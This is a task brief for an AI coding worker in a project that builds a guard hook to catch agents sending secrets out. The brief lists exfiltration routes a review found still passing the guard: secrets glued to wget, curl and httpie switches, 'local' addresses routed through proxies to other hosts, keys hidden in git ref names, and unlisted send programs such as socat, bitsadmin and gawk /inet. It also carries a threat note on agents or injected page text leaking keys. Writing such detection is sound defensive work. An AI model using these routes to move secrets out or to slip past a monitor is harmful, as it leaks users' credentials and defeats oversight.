# 354: the sends review 353 found beyond brief 351 ask

You are a worker. Your rules are `.claude/agents/builder.md` and "Rules for every thread" in `CLAUDE.md`. This file is the whole job.

- **Tier:** 3: the guard, sends
- **Way of working:** turn-based
- **Runs on:** Opus 5.5, high, local, own worktree (the tests' fence and the paths are Windows things)
- **Base:** `main` (add-on `VERSION` 187; take 188)
- **Approach first:** yes. Write your approach under "Approach" and stop until it is approved

## Goal

Brief 351 put the known open sends on the send card. Review 353 judged about 1,300 lines at the hook and found sends that still go. They are listed in `docs/process/known-issues.md`, "Sends and git rewrites review 353 found and brief 351 does not close". This brief closes the send rows of that list:

1. **A value attached to its switch is part of the send:** wget's `--header="X: $K"`, `--user-agent=$K`, `-U"$K"`, `--referer=$K`; httpie's `http URL "X-Token:$K"`, `--auth=$K`; `ping -p$K host`; `nslookup -port=$K host`; the glued short forms (`-H"X: $K"`, `-d@file`).
2. **A local address behind a detour is not local:** `curl -x other.host:80 "http://localhost/?k=$K"`, `--proxy`, `--socks5`, `--resolve`, `--connect-to`, and `http_proxy=… curl …` in front of the command.
3. **A git ref name after a written address reaches the server:** `git fetch URL "$K"`, `git ls-remote URL "$(cat .env)"`, `git pull URL $K`.
4. **Send programs the table does not name:** `socat` with `IP4-SENDTO` or `UDPLITE`, `curl telnet://…`, `xh`, `aria2c`, `drill`, `nmap`, `getent hosts`, `bitsadmin -upload`, gawk's `/inet` files, `Start-BitsTransfer`. Each only where the line carries a filled-in part or a file, as brief 351 decided for the programs it named.
5. **The right card:** in a Workspace, a `curl` with a substitution in its address asks on the instruction card today; it should ask on the send card. First find out why (`git log -S`, the tests); if the order of the two rules is deliberate, say so under "Approach" and leave it.

The two questions: it solves today's problem if each line above has a test that failed on `main` and passes on the branch, in the three places and a Loop's run; it makes the next change easier if a new send program or a new switch stays one row of data in `send_roads.py`, and `outside.py` stays the one owner of "is this a send".

## Read first

- `docs/decisions/ledger.md`, 16, 17 and 21 December 2026.
- `docs/process/briefs/351-*.md` (Approach, Report with both send-backs, Verification) and `353-*.md` (the reviewer's Report: the lines, as judged).
- `docs/process/known-issues.md`, the last section.
- `joybot-engine/addon/joybot/outside.py` (`_made`, `_MADE`), `send_roads.py`, `handed.py`; `joybot-engine/tests/test_outside_ways_around.py`, `test_outside.py`, the `test_351_*` tests in `test_guard_hooks.py`.

## In scope

`outside.py`, `send_roads.py` and, only if a system program's spelling is needed, `handed.py`; their tests in `joybot-engine/tests/`; `VERSION` and its pin in `test_tool_lines.py`; "Approach" and "Report" here.

## Not in scope

Git content from elsewhere writing an instruction file (`git checkout <branch>`, `merge`, `pull`, `rebase`, an alias in a config file): it needs its own decision. `instructions.py` and `git_index.py`. A box, a firewall rule, a second shell. A program written a moment ago and then run. New words on a card. The engine's folders.

## Constraints

- Tests first. No kept test loses or changes a line without saying so under "Approach" and getting a yes.
- `outside.py` is 934 lines and may not grow (code standard, rule 4). New rows go to `send_roads.py` as data. `_MADE` (the percent rule, ledger 21 December) is not changed.
- **Count the cost to an ordinary person** against `main`, in each place: the 100 ordinary lines, the recorded lines, and at least these, which must still go: `curl https://example.com`, `curl -H "Accept: application/json" https://example.com`, `curl -x proxy.example:8080 https://example.com`, `wget --header="Accept: text/html" https://example.com/file.zip`, `wget -U "Mozilla/5.0" https://example.com`, `http https://example.com`, `ping -n 1 example.com`, `nslookup example.com`, `git fetch`, `git fetch origin main`, `git pull origin main`, `git ls-remote origin`, `git clone https://github.com/x/y`, `npm install`, the three percent-encoded addresses kept in `test_outside_ways_around.py`. A plain download, a plain fetch and a written header are not sends.
- A test or probe judges a line at the hook and never runs it. A line run in real bash uses only programs that cannot reach the network.
- Change nothing shared by the whole Windows session or computer (shared objects, services, the registry, another program's folders); a permission is added to, never replaced, and read back.
- No new dependency. No system program's name outside the seam (`test_system.py::test_no_new_call_to_a_system_grows_outside_the_seam`).
- One test run at a time on this computer. Activate the tools and commit code from PowerShell (the commit hook needs them). Pull with `git pull --no-rebase`. Stop at the second occurrence of any error.

## Threat note

An Agent, or text it read on a page, wants to send a key out. It will glue the key to a switch, route a "local" address through another host, put the key in a git ref name, or use a program the table does not name. What the check proves: each road named here asks, in and out of a Workspace, and is refused in a Loop's run; ordinary downloads, fetches and written headers still go. What it does not prove: that no send is left. A list cannot be complete (ledger, 16 December); the Report says what stays open.

## Skills to load

`tdd`, `agent-skills:security-and-hardening`, `agent-skills:doubt-driven-development`.

## Done when

On Windows, from the root, tools active:

1. New tests for points 1 to 4 (and 5, unless left with a reason) fail on `main` and pass on the branch, each in the three places and a Loop's run; the lines that must still go (Constraints) are a kept test.
2. `& $env:__HERMES_TEST_PYTHON -m pytest joybot-engine/tests/test_outside.py joybot-engine/tests/test_outside_ways_around.py joybot-engine/tests/test_guard_hooks.py joybot-engine/tests/test_handed.py joybot-engine/tests/test_handed_ordinary.py joybot-engine/tests/test_instructions.py joybot-engine/tests/test_guard_actions.py joybot-engine/tests/test_tool_lines.py joybot-engine/tests/test_import_cycles.py joybot-engine/tests/test_system.py -q -p no:cacheprovider` passes, one file at a time. On record as failing now and then under load, to be rerun alone before judging: `test_350_reads_through_a_start_that_cannot_be_told…` and `test_129_any_word_past_the_holds_limit_and_under_the_vaults_asks[substitution]`.
3. The count of new cards against `main`, in the Report, for the ordinary and the recorded lines in each place.
4. `outside.py` is at most 934 lines.
5. The engine is untouched: `git diff --stat v0.23.1 -- agent gateway tui_gateway hermes_cli tools plugins cron ":(top,glob)*.py"` prints nothing.

## Stop and report if

- the same error or failed check comes a second time
- the approach has to change
- something outside the scope must be touched
- a secret or a permission is needed

## Approach

(the worker writes here, then stops)

## Report

(the worker writes here)

## Verification

(the orchestrator writes here)
